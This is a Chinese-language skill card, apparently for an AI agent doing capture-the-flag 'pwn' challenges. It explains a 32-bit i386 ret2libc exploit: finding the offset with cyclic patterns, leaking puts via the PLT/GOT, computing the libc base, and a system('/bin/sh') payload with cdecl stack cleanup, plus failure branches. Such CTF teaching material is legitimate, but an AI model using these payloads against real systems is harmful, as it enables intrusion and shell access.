---
name: pwn/ret2libc-i386
description: 32 位 i386 栈题：参数在栈上、返回后要自己清栈（cdecl）
when_to_use: 32 位 ELF（file 显示 Intel 80386）、栈溢出、NX 开、要打 ret2libc / ret2plt / system
categories: [pwn]
keywords: [i386, 32位, cdecl, add esp, ret2libc, 参数跳过]
triggers: [80386, i386, 32-bit, ELF 32, add esp, cdecl]
verify: 第二次崩溃点落在 /bin/sh 的 syscall 而不是又一次 SIGSEGV
---
## 适用

`file ./chal` 显示 `ELF 32-bit ... Intel 80386`，且栈溢出但程序里没有现成的后门函数。

## 步骤

1. `checksec --file=./chal`：NX / PIE / canary 一次看完；`readelf -s | grep -E 'puts|system'`。
2. 用模式串定偏移：`cyclic 200` 喂进去，崩溃后 `cyclic_find(eip)`；不要猜「大概 40 多」。
3. 泄露：`p32(elf.plt['puts']) + p32(main) + p32(elf.got['puts'])` —— **32 位参数直接压在返回地址后面**，没有 `pop rdi`。
4. `libc.address = leak - libc.symbols['puts']`，再发第二个 payload：
   `p32(libc.symbols['system']) + p32(clean) + p32(next(libc.search(b'/bin/sh')))`。
5. `clean` = 清栈 gadget（`add esp, 0x34`，或等长的 `pop;pop;ret` 填充）：cdecl 由调用者清参数，漏了会让下一次返回从错位处取参数。

## 判据

- 偏移 = `cyclic_find` 的返回值，且崩溃地址确实等于模式串该位置。
- 泄露值末三位与 `libc.symbols['puts']` 一致（真 libc 地址，不是 PLT）。
- shell 拿到后 `id` 有输出。

## 失败分支

- 又崩在 SIGSEGV 且 EIP 不像 gadget → 栈没清干净或参数少一个：按 `4*(n+1)` 重算清栈长度。
- `system` 拿到的是垃圾参数 → 检查 `[ret 占位][arg1]` 顺序，32 位不需要对齐填充但要占位。
- 远程 libc 与本地不同 → 用题目给的 `libc.so.6`，别赌本机。
- 全程没有泄露点时 → 先确认 `puts@plt` 是否被 `full RELRO` 锁死，改打栈或 `__free_hook`。
